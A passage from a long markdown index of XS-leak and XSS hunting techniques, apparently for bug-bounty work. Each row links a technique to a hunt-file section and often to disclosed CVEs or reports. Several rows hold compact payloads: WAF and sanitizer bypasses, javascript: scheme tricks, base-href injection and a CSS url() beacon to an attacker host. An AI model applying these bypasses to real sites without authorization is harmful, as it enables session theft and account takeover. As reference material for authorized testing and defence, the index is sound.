| window.length frame-count | iframable page; count differs by state | hunt-xs-leak.md → Payload & Detection Patterns | CVE-2020-16012 |
| window.name redirect leak | window.open handle survives redirect chain | hunt-xs-leak.md → Payload & Detection Patterns | H1 #160498 |
| Resource timing oracle | performance.getEntriesByType duration delta | hunt-xs-leak.md → Payload & Detection Patterns | - |
| CSP violation report channel | securitypolicyviolation + report-uri fires per state | hunt-xs-leak.md → Payload & Detection Patterns | CVE-2022-22745 |
| MediaError code leak | video.error.message differs | hunt-xs-leak.md → Payload & Detection Patterns | CVE-2022-34477 |
| Cache oracle | Cache-Control missing on authed GET; fast load one state | hunt-xs-leak.md → Payload & Detection Patterns | - |
| history.length / window.closed | popup open/close flips with state | hunt-xs-leak.md → Payload & Detection Patterns | - |
| ETag-length oracle | If-None-Match + error-page body length | hunt-xs-leak.md → Payload & Detection Patterns | H1 #92716 |
| Chromium connection-pool ordering (XSS-Leak) | exhaust 255 sockets; race same-priority racer vs delayed host | hunt-xs-leak.md → Crown Jewel Targets | Abello babelo.xyz |
| Pool lexicographic redirect-host leak | window.open /login 302 → admin.* vs app.*; single comparison | hunt-xs-leak.md → Payload & Detection Patterns | Abello babelo.xyz |
| Cross-domain INITIAL_STATE JS leak | cookie-auth JS embeds __INITIAL_STATE__; cross-origin script oracle | hunt-xs-leak.md → Real Impact Examples | H1 #2244229 |
| Imgur owner deanonymization | protected resource 2xx owner / 4xx other; script-tag events | hunt-xs-leak.md → Real Impact Examples | H1 #723175 |
| Twitter LeakyImages | authenticated image reflects auth state cross-site | hunt-xs-leak.md → Real Impact Examples | H1 #329957 |
| Twitter private-program disclosure | logged-in vs out responses distinguishable | hunt-xs-leak.md → Real Impact Examples | H1 #92716 |
| Coinbase window.opener Safari leak | external links without rel=noopener | hunt-xs-leak.md → Real Impact Examples | H1 #160498 |
| Brave window.caches tracking | Cache API browser-global state survives Shields | hunt-xs-leak.md → Real Impact Examples | H1 #1668815 |
| PHP max_input_vars → quirks mode | flood query keys ≥1001; warning before DOCTYPE; BackCompat | hunt-xs-leak.md → Step-by-Step Hunting Methodology | arkark pure-leak |
| Quirks-mode CSS MIME bypass | same-origin non-text/css loads as stylesheet under BackCompat | hunt-xs-leak.md → Common Root Causes | arkark pure-leak |
| :valid + pattern attr-selector ban bypass | attribute selectors filtered; input pattern=.+GUESS.+; div:has(input:valid) | hunt-xs-leak.md → Bypass Techniques | arkark pure-leak |
| embed frame-counting zero-network exfil | url() blocked by default-src self; embed display:none drops window.length | hunt-xs-leak.md → Bypass Techniques | arkark pure-leak |
| Navigation API error-page history leak | built-in error page cross-origin; navigation.entries()[0].url recovers code | hunt-xs-leak.md → Real Impact Examples | Jorian Woltjer |
| OAuth dirty-dance redirect stop | cancel/pause redirect; ?code= unconsumed | hunt-xs-leak.md → Bypass Techniques | Jorian Woltjer |
| Chrome Dangling Markup nav block | < + \n/\t in mid-URL cancels client-side redirect | hunt-xs-leak.md → Bypass Techniques | Jorian Woltjer |
| Cookie-bombing path-scoped 431 | Path=/callback fillers; callback 431s only | hunt-xs-leak.md → Bypass Techniques | Jorian Woltjer |
| WAF-triggered generic page | reflect <script> in state=; callback trips WAF; code fresh | hunt-xs-leak.md → Bypass Techniques | Jorian Woltjer |
| 2MB URL hard limit length oracle | hash fragment counts; binary-search secret URL-part length | hunt-xs-leak.md → Bypass Techniques | Jorian Woltjer |
| Client-side nav throttle 200/10s | pre-exhaust budget from same-site gadget; target location= denied | hunt-xs-leak.md → Bypass Techniques | Jorian Woltjer |
| Sandbox without allow-forms freeze | iframe sandbox blocks auto-submit; planted javascript: clickable | hunt-xs-leak.md → Real Impact Examples | Jorian Woltjer |
| DOMPurify style passthrough CSS injection | sanitizer passes <style>; no XSS but CSS injection survives | hunt-xs-leak.md → Bypass Techniques | Voorivex |
| Google Ads viewthroughconversion selector oracle | sandbox appends query string into script src; html:has(script[src*=...]) | hunt-xs-leak.md → Real Impact Examples | Voorivex 2×$4850 |
| CSS sequential import chaining | @import blocks until /leak fires; two-char prefix recursion | hunt-xs-leak.md → Bypass Techniques | @d0nutptr, Voorivex |
| CSS :is(div) specificity ladder | one :is(div) per round so later rules win | hunt-xs-leak.md → Bypass Techniques | Voorivex |
| Firefox script/link load-error events | cross-origin resource existence via load/error | hunt-xs-leak.md → Disclosed Report Citations | CVE-2025-5263, CVE-2025-5266 |
| SameSite=Lax same-site subdomain leak | domain-scoped cookies shared; PoC from attacker subdomain | hunt-xs-leak.md → Bypass Techniques | CVE-2022-22745 |
| COOP missing window.open handle | attacker keeps window.open handle across redirect | hunt-xs-leak.md → Attack Surface Signals | H1 #160498 |
| CORP missing subresource probe | scripts/images/fonts loadable cross-origin; timing | hunt-xs-leak.md → Bypass Techniques | CVE-2022-34477 |
| State-encoded status codes | protected page 2xx owner / 4xx other | hunt-xs-leak.md → Common Root Causes | H1 #723175 |
| Authenticated cache oracle | Cache-Control on authed GETs; cache discrimination | hunt-xs-leak.md → Common Root Causes | - |
| window.name persistence | app forwards window.name across navigation | hunt-xs-leak.md → Common Root Causes | - |

## XSS

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Reflected / stored / DOM reflection classification | any user-controlled string reaches HTML/JS sink | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Canary / marker discipline before reflection claim | any candidate reflection; baseline has no natural marker match | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Probe sanitizer with harmless canary first | reflection suspected; encoding unknown | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Allowlisted tag-combo mXSS (math/svg+style) | sanitizer allowlists style plus math or svg | hunt-xss.md → Payload & Detection Patterns | - |
| SVG upload / image/svg+xml CSP gap | upload or inline SVG; CSP differs from HTML | hunt-xss.md → Payload & Detection Patterns | - |
| Markdown / RDoc / Kroki / diagram renderer injection | wiki, README, docs, diagram endpoints | hunt-xss.md → Payload & Detection Patterns | - |
| Redirect / return_url scheme injection | ?redirect= / ?return_url= / ?next= present | hunt-xss.md → Payload & Detection Patterns | - |
| UTM / analytics param reflection | marketing pages reflect utm_* unsanitized | hunt-xss.md → Attack Surface Signals | - |
| CSP nonce-reuse via Disk Cache / bfcache | HTML injection + weak/missing style-src + nonce page cacheable | hunt-xss.md → Step-by-Step Hunting Methodology | Jorian Woltjer |
| Nonce leak via CSS attribute-selector on meta[content] | CSP nonce in meta tag; style-src missing or unsafe-inline | hunt-xss.md → Bypass Techniques | 0CTF/TCP newdiary |
| Chrome CSS attr() single-request nonce leak | Chrome-only; single request leak of full nonce | hunt-xss.md → Bypass Techniques | - |
| Cache-poison reflected XSS to stored-equivalent | CDN-fronted page; unkeyed input reflected | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Headed-browser validation mandatory | every XSS claim before logging | hunt-xss.md → Validation Subagent | - |
| OOB-Or-It-Didn't-Happen gate (blind/stored) | blind or stored XSS without direct confirmation | hunt-xss.md → OOB-Or-It-Didn't-Happen Gate | - |
| Plant blind-XSS beacons in admin-viewed fields | error messages, Source/ReturnUrl, UA, email, filenames | hunt-xss.md → OOB-Or-It-Didn't-Happen Gate | - |
| DOM sink grep: location.search.slice, $(), toastr | source review; generic sink lists incomplete | hunt-xss.md → Disclosed Report Techniques | - |
| jQuery $() wrapping server/API strings as selector-to-node sink | attacker string reaches $() then attr/href | hunt-xss.md → Disclosed Report Techniques | - |
| Toastr / notification-toast unescaped message sink | API error message/title rendered by toast handler | hunt-xss.md → Disclosed Report Techniques | - |
| Clipboard custom-MIME paste sink | paste handler reads rich MIME into innerHTML | hunt-xss.md → Disclosed Report Techniques | - |
| Reveal.js notes postMessage → innerHTML | presentation notes handler; no origin check | hunt-xss.md → Disclosed Report Techniques | - |
| Angular CSTI detect + sandbox escape | Angular templates; {{7*7}} probes | hunt-xss.md → Disclosed Report Techniques | - |
| React dangerouslySetInnerHTML param pollution | unknown ?error[props] keys serialized into React element | hunt-xss.md → Disclosed Report Techniques | - |
| Client-config JSON injection (?config=) | Partial<{}> schema overwrites api.redirect / account.* | hunt-xss.md → Disclosed Report Techniques | - |
| Mermaid / diagram directive init JSON injection | Mermaid/diagram render; %%{init:...}%% path | hunt-xss.md → Disclosed Report Techniques | - |
| ESI injection via HTTP header dump | ESI-parseable responses; esi:vars cookie dump | hunt-xss.md → Disclosed Report Techniques | - |
| RSS feed-reader link scheme injection | app RSS reader; javascript: alternate href | hunt-xss.md → Disclosed Report Techniques | - |
| SSRF-render XSS (server fetch + path render) | server fetches attacker URL and renders path | hunt-xss.md → Disclosed Report Techniques | - |
| Uppercase-normalization bypass (octal escapes) | WAF strtouppers; payload has no alphabetic chars | hunt-xss.md → Disclosed Report Techniques | - |
| Tag-removal reassembly | filter strips tags; fragments rejoin | hunt-xss.md → Disclosed Report Techniques | - |
| Split-token attribute reconstruction at runtime | blacklist scans attributes; document.write reassembles | hunt-xss.md → Disclosed Report Techniques | - |
| Length-limit payload split across fields | multi-field concat render; DM/group names | hunt-xss.md → Disclosed Report Techniques | - |
| Nested-array parameter key as HTML attribute | array key reflected as object key then attribute | hunt-xss.md → Disclosed Report Techniques | - |
| Null-byte attribute-name split | null byte splits attribute names | hunt-xss.md → Disclosed Report Techniques | - |
| Leading <<> prefix past naive < strip | filter strips single < only | hunt-xss.md → Disclosed Report Techniques | - |
| Parenthesized-call evasion (fn)(1) | filters match literal alert( | hunt-xss.md → Disclosed Report Techniques | - |
| Case-mixed event handlers | WAF matches lowercase on* only | hunt-xss.md → Disclosed Report Techniques | - |
| \x3c/\x3e hex-escape polyglot | JS lexer decodes hex after server filter | hunt-xss.md → Disclosed Report Techniques | - |
| Noscript raw-text breakout | noscript element present; </noscript> honored | hunt-xss.md → Disclosed Report Techniques | - |
| Space-free multi-context closer | no-space WAF; closes Title/Textarea/Script | hunt-xss.md → Disclosed Report Techniques | - |
| String.fromCharCode quote/space-free exfil | filters block quotes/spaces/cookies literal | hunt-xss.md → Disclosed Report Techniques | - |
| Legacy CSS expression() injection | IE≤10 / legacy products still in scope | hunt-xss.md → Disclosed Report Techniques | - |
| javascript:// newline-scheme bypass | contiguous scheme check; CRLF in scheme | hunt-xss.md → Disclosed Report Techniques | - |
| Append //valid-url to pass URL validation | URL must look like http(s) | hunt-xss.md → Disclosed Report Techniques | - |
| accesskey + onclick/onfocus low-interaction | hidden-input reflection; Alt+Shift+X | hunt-xss.md → Disclosed Report Techniques | - |
| autofocus blind-XSS self-decode | admin/livechat widgets; no interaction | hunt-xss.md → Disclosed Report Techniques | - |
| CSS animation event handler | attribute allowlist blocks common on* but not animation | hunt-xss.md → Disclosed Report Techniques | - |
| Client-side validation bypass (F12) | type=email etc. only client-validated | hunt-xss.md → Disclosed Report Techniques | - |
| CSS-only UI redressing / 2FA phish overlay | avatar/style breakout; no JS needed | hunt-xss.md → Disclosed Report Techniques | - |
| Relative Path Overwrite CSS exfil | theme.<param>.css path traversal to OAuth redirect | hunt-xss.md → Disclosed Report Techniques | - |
| CSP frame-src registrable-host abuse | frame-src whitelists *.firebaseapp.com class | hunt-xss.md → Disclosed Report Techniques | - |
| Login-CSRF chain for self-XSS | self-XSS in username/bio; no stored payload | hunt-xss.md → Disclosed Report Techniques | - |
| Credentialless-iframe elevation of self-XSS | two frames; credentialless same-origin with regular | hunt-xss.md → Disclosed Report Techniques | - |
| Login CSRF with CAPTCHA relay (CAPTCHA ≠ CSRF) | login form + CAPTCHA; WebSocket relay | hunt-xss.md → Disclosed Report Techniques | - |
| Reverse clickjacking for login | login CSRF absent; overlay real login form | hunt-xss.md → Disclosed Report Techniques | - |
| fetchLater deferred request (X-Frame-Options: Deny) | framing blocked; ATO/privilege-change queued | hunt-xss.md → Disclosed Report Techniques | - |
| Search-engine snippet-rendering stored XSS | indexable site; truncated tag fires on SE origin | hunt-xss.md → Disclosed Report Techniques | - |
| POST body echoed on .html extension | path ends .html; text/plain CSRF form | hunt-xss.md → Disclosed Report Techniques | - |
| Safari-only postMessage host-check bypass | javascript:// fake authority; a.host non-empty Safari | hunt-xss.md → Disclosed Report Techniques | - |
| Widget/embed iframe delivery | vulnerable widget param breaks JS context | hunt-xss.md → Disclosed Report Techniques | - |
| form action attribute sink via open redirect | query lands decoded in form action | hunt-xss.md → Disclosed Report Techniques | - |
| Numeric-field blind spot | longitude/latitude skip validation | hunt-xss.md → Disclosed Report Techniques | - |
| Error-page / 404 JSON path reflection | JSON 404 echoes URL path verbatim | hunt-xss.md → Disclosed Report Techniques | - |
| Trailing blank params reflection | &so=&o= into hidden inputs | hunt-xss.md → Disclosed Report Techniques | - |
| Android exported Activity WebView extras | mobile app; loadDataWithBaseURL with JS | hunt-xss.md → Disclosed Report Techniques | - |
| <base href> injection via pathname / empty-repo | //host//attacker/... base; CSP base-uri missing | hunt-xss.md → Disclosed Report Techniques | - |
| Doc-generator filename injection (RDoc etc.) | rdoc --all; filenames unescaped in index | hunt-xss.md → Disclosed Report Techniques | - |
| Repo-file-verbatim sink (wiki serves committed HTML) | VCS/static host serves committed HTML raw | hunt-xss.md → Disclosed Report Techniques | - |
| .tar.gz / ZIP MIME-sniff XSS | IE content-type sniffing; polyglot upload | hunt-xss.md → Disclosed Report Techniques | - |
| Plugin error → stored admin XSS | malformed plugin param; error banner persisted | hunt-xss.md → Disclosed Report Techniques | - |
| Message-type render-path bypass | Rocket.Chat system MessageTypes skip escapeHTML | hunt-xss.md → Disclosed Report Techniques | - |
| WebSocket frame tampering for link scheme | WS undo/redo links; ^https?:$ guard only on share path | hunt-xss.md → Disclosed Report Techniques | - |
| js-xss parser differential via onIgnoreTag | conditional-comment tags; browser vs library parse | hunt-xss.md → Disclosed Report Techniques | - |
| Rails TagHelper data:/aria: key injection | user string as data/aria hash key | hunt-xss.md → Disclosed Report Techniques | - |
| data-disable-with Rails-UJS attribute | data-* not in DOMPurify strip list | hunt-xss.md → Disclosed Report Techniques | - |
| Remote-JSON content param (colon-composite) | ?lf-content=attacker:collection:content | hunt-xss.md → Disclosed Report Techniques | - |
| Flash SWF malformed-param-name bypass | invalid %g escape stripped; flashVars scrubber fails | hunt-xss.md → Disclosed Report Techniques | - |
| callback GET param as global function name | parent.{callback}(...) reflection | hunt-xss.md → Disclosed Report Techniques | - |
| OAuth redirect_uri → attacker CORS JSON → template | authorize page interpolates authorize_url | hunt-xss.md → Disclosed Report Techniques | - |
| OAuth error-template reflection | omit client_id; unescaped redirect_uri in template | hunt-xss.md → Disclosed Report Techniques | - |
| OAuth response_mode web_message→fragment token theft | token in fragment; same-origin iframe reads parent | hunt-xss.md → Disclosed Report Techniques | - |
| Third-party script-load param as JSONP gadget | app loads kxsrc / beacon URL; callback reflected | hunt-xss.md → Disclosed Report Techniques | - |
| Path traversal to same-origin JSONP | tags=../../ path traversal to JSONP endpoint | hunt-xss.md → Disclosed Report Techniques | - |
| Referer token leak via missing referrer meta | reader has meta referrer; loading template lacks it | hunt-xss.md → Disclosed Report Techniques | - |
| CSP nonce placeholder substitution | template placeholders (%READER-TITLE-NONCE%) post-CSP | hunt-xss.md → Disclosed Report Techniques | - |
| Cloud-bucket takeover as XSS vector | script/JSON from unregistered GCS/S3 bucket | hunt-xss.md → Disclosed Report Techniques | - |
| jQuery $('<ul>').append(html) executes script | strict-dynamic; user string into jQuery append | hunt-xss.md → Disclosed Report Techniques | - |
| Angular 1.1.5 [[ ]] delimiter CSTI | old Angular; not {{ }} | hunt-xss.md → Disclosed Report Techniques | - |
| Dual-context probe payload | one payload covers script breakout + {{ }} CSTI | hunt-xss.md → Disclosed Report Techniques | - |
| indexOf-substring not prefix URL check | ionUrl=javascript:...//https:// | hunt-xss.md → Disclosed Report Techniques | - |
| Cookie-as-storage stored XSS | cookie value reflected unsanitized; hidden-iframe CSRF | hunt-xss.md → Disclosed Report Techniques | - |
| Regex img-parser bypass | non-greedy #<img([^>]+?)src# capture broken by mixed quotes | hunt-xss.md → Disclosed Report Techniques | - |
| Full-viewport overlay stored XSS trigger | nickname onmouseover + huge style | hunt-xss.md → Disclosed Report Techniques | - |
| HTTP parameter pollution to split script | two same-param values merge via JS comment | hunt-xss.md → Disclosed Report Techniques | - |
| IE 302-redirect raw-path delivery | IE won't percent-encode on redirect; 404 XSS | hunt-xss.md → Disclosed Report Techniques | - |
| SQL-error-echo XSS | base64 param becomes malformed SQL; error reflects HTML | hunt-xss.md → Disclosed Report Techniques | - |
| JSON object KEY as payload | keys skipped while values escaped | hunt-xss.md → Disclosed Report Techniques | - |
| Keyword-free accessor via toString(30) | 8680439..toString(30) = alert | hunt-xss.md → Disclosed Report Techniques | - |
| Avatar-render JSON param injection | pd2/jaw; PNG renderer 500 reflects payload as text/html | hunt-xss.md → Disclosed Report Techniques | - |
| Stored XSS in default branch name | <Base Href=//attacker> on empty-repo/setup | hunt-xss.md → Disclosed Report Techniques | - |
| Referer → plugin-editor blind XSS (WP Stream) | redirect to plugin-editor.php?file=; Stream stores | hunt-xss.md → Disclosed Report Techniques | - |
| Activity-log / admin-tool blind XSS | internal data tools render values as HTML | hunt-xss.md → Disclosed Report Techniques | - |
| Import-smuggling stored XSS | POST /api/v4/import/github github_hostname | hunt-xss.md → Disclosed Report Techniques | - |
| Federated-embed trust (Mastodon remote JSON) | remote server returns javascript: url into iframe src | hunt-xss.md → Disclosed Report Techniques | - |
| CSP bypass via app-proxy endpoint | same-origin PHP/RPC proxy echoes content without framework CSP | hunt-xss.md → Disclosed Report Techniques | - |
| Trusted-storage-origin XSS chain | upload HTML to trusted S3; load via imageproxy | hunt-xss.md → Disclosed Report Techniques | - |
| window.open("javascript:...") opener XSS | Embedded App SDK button href; about:blank shares domain | hunt-xss.md → Disclosed Report Techniques | - |
| OIDC discovery JSON reflection | authorization_endpoint into meta refresh | hunt-xss.md → Disclosed Report Techniques | - |
| Session-storage reflected XSS | value stored per-session; echoed in JS block on other page | hunt-xss.md → Disclosed Report Techniques | - |
| Missing-Content-Type MIME-sniff stored XSS | JSONP proxy omits Content-Type; browser sniffs | hunt-xss.md → Disclosed Report Techniques | - |
| base64-encoded JSON config param | encodedForm=eyJ... decoded server-side | hunt-xss.md → Disclosed Report Techniques | - |
| Upload ERROR-path XSS | plupload size error interpolates file.name | hunt-xss.md → Disclosed Report Techniques | - |
| Non-browser desktop-client XSS (filename/notify) | desktop sync/chat clients render filenames as HTML | hunt-xss.md → Disclosed Report Techniques | - |
| Desktop-client profile fields HTML | Full Name / Status / Talk messages as HTML | hunt-xss.md → Disclosed Report Techniques | - |
| Browser-extension innerHTML sink | subject param → modalElement.innerHTML | hunt-xss.md → Disclosed Report Techniques | - |
| SVG use href="data:image/svg+xml;base64,..." | allowlist has svg+use; pulls external SVG | hunt-xss.md → Disclosed Report Techniques | - |
| Autolink-breakout prefix | https://example.com/"&gt;... breaks out of <a> | hunt-xss.md → Disclosed Report Techniques | - |
| Kroki precedence bug (GitLab) | pre[lang] overrides code[lang]; attr inject into img src | hunt-xss.md → Disclosed Report Techniques | - |
| Only <html> tag rejected-not-blocked | field rejects all HTML except <html> itself | hunt-xss.md → Disclosed Report Techniques | - |
| Dangling-markup mutation XSS | unclosed <base target=" swallows DOM | hunt-xss.md → Disclosed Report Techniques | - |
| Phabricator remarkup meme-macro nested parsing | {meme, src=...} macro engine | hunt-xss.md → Disclosed Report Techniques | - |
| object type="text/x-scriptlet" CSP bypass | object/scriptlet not blocked by script-src | hunt-xss.md → Disclosed Report Techniques | - |
| isindex legacy element carrier | </pre> raw-text breakout + <isindex> | hunt-xss.md → Disclosed Report Techniques | - |
| Sanitizer string-reassembly (strip single char) | server strips ALL "; feed doubly-mangled payload | hunt-xss.md → Disclosed Report Techniques | - |
| XSS via HTTP method itself | garbage method reflected in 405 error | hunt-xss.md → Disclosed Report Techniques | - |
| Fragmented-param via location.href parsing | ?#&user=...; script parses href not search | hunt-xss.md → Disclosed Report Techniques | - |
| Cookie parsing smuggling (space-split) | backend splits cookies on SPACES; Max-Age persistent | hunt-xss.md → Disclosed Report Techniques | - |
| postMessage → ajax gadget (Marketo) | XDFrame $.ajax(message) no origin; JSONP dataType | hunt-xss.md → Disclosed Report Techniques | - |
| DOM remote-script sink (pr_zip_location) | param becomes part of dynamically-loaded script src | hunt-xss.md → Disclosed Report Techniques | - |
| jQuery selector-attribute injection from hash | #a.remote[href$=...]; jQuery 1.10.1 | hunt-xss.md → Disclosed Report Techniques | - |
| localStorage.setItem sink | q="-alert(...)-" breaks string assignment | hunt-xss.md → Disclosed Report Techniques | - |
| CSV/markup dialect matrix | md, RDoc, rst, textile, kramdown, Asciidoc | hunt-xss.md → Disclosed Report Techniques | - |
| javascript:// fake authority scheme | javascript://alert();%2f%2f@ passes validators | hunt-xss.md → Disclosed Report Techniques | - |
| Emoji-pack import XSS (phpBB) | acp_icons SMILEY_IMG unescaped; pak=/proc/self/fd race | hunt-xss.md → Disclosed Report Techniques | - |
| lodash _.template / twine data-define eval | Modal.input data-define attr → new Function | hunt-xss.md → Disclosed Report Techniques | - |
| _.template CSTI via array params | ?custom[0][icon]=...; widgets.wp.com origin | hunt-xss.md → Disclosed Report Techniques | - |
| Text→innerHTML round-trip | replyTo() re-injects DOM text as HTML | hunt-xss.md → Disclosed Report Techniques | - |
| Sanitizer-itself-is-the-sink (HTMLJanitor) | sandbox.innerHTML in live document during clean() | hunt-xss.md → Disclosed Report Techniques | - |
| ng-bindable Angular 1 detection | page source attr; $evalAsync UnaryExpression override | hunt-xss.md → Disclosed Report Techniques | - |
| Rails Action Text editor sink | action-text-attachment; fires in editor not show | hunt-xss.md → Disclosed Report Techniques | CVE-2024-34341 |
| Trix editor paste-sink | data-trix-attachment JSON content | hunt-xss.md → Disclosed Report Techniques | CVE-2024-34341 |
| Trix / Text paste-plaintext sink | ctrl-shift-v writes innerHTML before schema filter | hunt-xss.md → Disclosed Report Techniques | - |
| PM reply-quote textarea breakout | sanitized message raw inside <textarea> when quoted | hunt-xss.md → Disclosed Report Techniques | - |
| jQuery escapeSelector surrogate-pair bug | charCodeAt escapes one code unit; selector inject | hunt-xss.md → Disclosed Report Techniques | - |
| Markdown image-src scheme gap | ![alt](javascript:...) not blocked on image src | hunt-xss.md → Disclosed Report Techniques | - |
| SVG XML-entity whitelist disable | <!ENTITY> declaration disables element whitelist | hunt-xss.md → Disclosed Report Techniques | - |
| SVG SMIL mutation (animate → javascript:) | href starts safe; <animate> rewrites at render | hunt-xss.md → Disclosed Report Techniques | HTML5sec #130 |
| Control-char scheme bypass in markdown | \x01java\x03script: interleaved control chars | hunt-xss.md → Disclosed Report Techniques | - |
| Optional-chaining Akamai bypass | top/**/?.['ale'%2B'rt']; document+cookie | hunt-xss.md → Disclosed Report Techniques | - |
| Safari-only event handlers F5 ASM misses | onwebkitplaybacktargetavailabilitychanged | hunt-xss.md → Disclosed Report Techniques | - |
| onbeforescriptexecute Firefox catalog | 11 WAF-missed events: onsearch, onpopstate, etc. | hunt-xss.md → Disclosed Report Techniques | - |
| Double-encoded quote in URL path | %2522 in PATH breaks <link rel=canonical> href | hunt-xss.md → Disclosed Report Techniques | - |
| Regex tag-strip bypass via double open bracket | <<a/:<"a">img... leftover reassembles | hunt-xss.md → Disclosed Report Techniques | - |
| Request-URI parser differential | //x:1/:///%01javascript:... | hunt-xss.md → Disclosed Report Techniques | - |
| Unquoted-attribute space injection | <>=" all filtered; a+readonly disables input | hunt-xss.md → Disclosed Report Techniques | - |
| VCS-config / metadata-as-HTML sinks | .gitmodules url; WP theme Template Name comment | hunt-xss.md → Disclosed Report Techniques | - |
| Markup-renderer mXSS (GitLab Banzai) | HTML4 Nokogiri vs HTML5 parser diff | hunt-xss.md → Disclosed Report Techniques | - |
| Format-string / template-placeholder scheme injection | Weblate Editor Link %(branch)s | hunt-xss.md → Disclosed Report Techniques | - |
| postMessage + File own-property escaping bypass | read-only .name not own property → innerHTML | hunt-xss.md → Disclosed Report Techniques | - |
| Rails t() translation-key XSS | _html suffix missing-key html_safe | hunt-xss.md → Disclosed Report Techniques | CVE-2020-15169 |
| Browser-CSP-support detection (IE11) | stored XSS fires only in IE11 | hunt-xss.md → Disclosed Report Techniques | - |
| Rocket.Chat chat.postMessage attachments gate | fields[0][value] renders HTML only when image_url set | hunt-xss.md → Disclosed Report Techniques | - |
| Hex-escape server-vs-browser decode gap | \x3cscript\x3e passes <> filter; browser decodes | hunt-xss.md → Disclosed Report Techniques | - |
| Call-expression XOR + backtick dodge | OnFocus=;1^(print)``^1 | hunt-xss.md → Disclosed Report Techniques | - |
| Uppercase + hex-escape allowlist bypass | javascripT:paypal.com; PAYPAL.com global | hunt-xss.md → Disclosed Report Techniques | - |
| Substring-removal filter reassembly | htthttpps reassembles to https | hunt-xss.md → Disclosed Report Techniques | - |
| Whitespace-inside-scheme bypass | javascript\n:alert; %19Jav%09asc%09ript%3a | hunt-xss.md → Disclosed Report Techniques | - |
| Trailing http:// substring trick | javascript:alert(...+"http://") passes contains-check | hunt-xss.md → Disclosed Report Techniques | - |
| Entity-encoded bracket reconstruction | /&gt;_lt;_script&gt;... reconstructs at render | hunt-xss.md → Disclosed Report Techniques | - |
| Backslash-before-quote filter | filter escapes " not '; use single-quoted attrs | hunt-xss.md → Disclosed Report Techniques | - |
| Server-level 400 error page XSS | malformed TE:chunked + CL; Apache echoes body | hunt-xss.md → Disclosed Report Techniques | - |
| Path-concat open redirect accepts javascript: | /sign-inhttps://host/javascript:.../ prefix-pass | hunt-xss.md → Disclosed Report Techniques | - |
| CSS-escape string-token breakout | content:"\0026quot;; background:url(...)" | hunt-xss.md → Disclosed Report Techniques | - |
| Unquoted url() paren-breakout | );background:url(//attacker/track) | hunt-xss.md → Disclosed Report Techniques | - |
| CSS sanitizer exact-match bypass | position: fixed !important vs strcasecmp fixed | hunt-xss.md → Disclosed Report Techniques | - |
| window.opener postMessage check bypass | e.source===window.opener not origin | hunt-xss.md → Disclosed Report Techniques | - |
| Shopify.API.setWindowLocation javascript: | cookie-stuffing RFC-6265 longer-path priority | hunt-xss.md → Disclosed Report Techniques | - |
| Trust-any-tenant-shop postMessage | createMapAndMarkers title HTML on checkout origin | hunt-xss.md → Disclosed Report Techniques | - |
| Hash-param remote-script sink ($.getScript) | tv-chart.html#indicatorsFile= | hunt-xss.md → Disclosed Report Techniques | - |
| Chained query→fragment sink | ?q= writes innerHTML=location.hash | hunt-xss.md → Disclosed Report Techniques | - |
| Extension hash→navigation sink | #file:/// + a[download] href=location.hash.slice(1) | hunt-xss.md → Disclosed Report Techniques | - |
| jQuery $.ajax auto-eval of attacker JS | application/javascript response auto-evals | hunt-xss.md → Disclosed Report Techniques | - |
| Spreadsheet-cell sink (XLSX → HTML td) | exceljs parse-preview | hunt-xss.md → Disclosed Report Techniques | - |
| MathML upload MIME gap (.mml) | application/mathml+xml served inline; Firefox | hunt-xss.md → Disclosed Report Techniques | HTML5sec #130 |
| HTML file-export / GDPR Download My Data | export writes msg+username raw to .html | hunt-xss.md → Disclosed Report Techniques | - |
| Filename→authenticated request gadget | import page innerHTML; button formaction email ATO | hunt-xss.md → Disclosed Report Techniques | - |
| Flash SharedObject poisoning | moogaloop.swf?cdn_url= loads attacker SWF | hunt-xss.md → Disclosed Report Techniques | - |
| WP custom-post-type contributor meta gap | register_post_type capabilities edit_posts | hunt-xss.md → Disclosed Report Techniques | - |
| Broken-theme folder-name reflection | rename theme dir to payload; wp-admin detail | hunt-xss.md → Disclosed Report Techniques | - |
| Server-side template JS-string interpolation | [[ const n='${name}' ]] bracket-template | hunt-xss.md → Disclosed Report Techniques | - |
| Error-dialog XSS that's actually STORED | unsanitized ID persists server-side | hunt-xss.md → Disclosed Report Techniques | - |
| text/plain MIME-sniff (IE<10) | cure53; check Content-Type before dismiss | hunt-xss.md → Disclosed Report Techniques | - |
| Universal XSS via first-party asset + postMessage | AV URL-Advisor balloon path traversal | hunt-xss.md → Disclosed Report Techniques | - |
| MITM body-field relocation | Fiddler moves XSS; body byte-length identical | hunt-xss.md → Disclosed Report Techniques | - |
| esc_url() bypass via legacy %uXXXX | %u003A → &#58; after esc_url | hunt-xss.md → Disclosed Report Techniques | - |
| Scheme-colon hex-escape lazy activation | stripcslashes \x3a→: at admin re-save | hunt-xss.md → Disclosed Report Techniques | - |
| wp_targeted_link_rel() attribute-position regex | rel= onmouseover inject in title | hunt-xss.md → Disclosed Report Techniques | - |
| CSS-escape in function NAME | background:u\72l(http://foo.com) | hunt-xss.md → Disclosed Report Techniques | - |
| Rails link_to fed from params | ?back=javascript%3Aalert(boom)%3B | hunt-xss.md → Disclosed Report Techniques | H1 #755354 |
| Rails j()/escape_javascript template-literal gap | backticks and ${} not escaped | hunt-xss.md → Disclosed Report Techniques | - |
| AutoLinker regex no-protocol-allowlist | SyntaxHighlighter /w+:\/\/ | hunt-xss.md → Disclosed Report Techniques | - |
| Autolink-idempotency double URL→link | markdown rendered twice; second nests live tag | hunt-xss.md → Disclosed Report Techniques | - |
| AutoLinker+Markdown space-attr breakout | Array.prototype[Symbol.hasInstance]=eval | hunt-xss.md → Disclosed Report Techniques | - |
| Sanitizer anchored to first line only | leading \r\n bypasses sanitizer | hunt-xss.md → Disclosed Report Techniques | - |
| High-hex-byte WAF filter bypass | %80–%FF between %2522 and %2520 | hunt-xss.md → Disclosed Report Techniques | - |
| Double-encoded space in self-referential param | %2520 in unsafe_link nested param | hunt-xss.md → Disclosed Report Techniques | - |
| Complementary-param gating | payload fires only when sibling params populated | hunt-xss.md → Disclosed Report Techniques | - |
| Function-call argument injection | ?auth_code=,%20alert(123)); | hunt-xss.md → Disclosed Report Techniques | - |
| Backslash-reassembly (sacrificial backslashes) | server strips \; tag reassembles | hunt-xss.md → Disclosed Report Techniques | - |
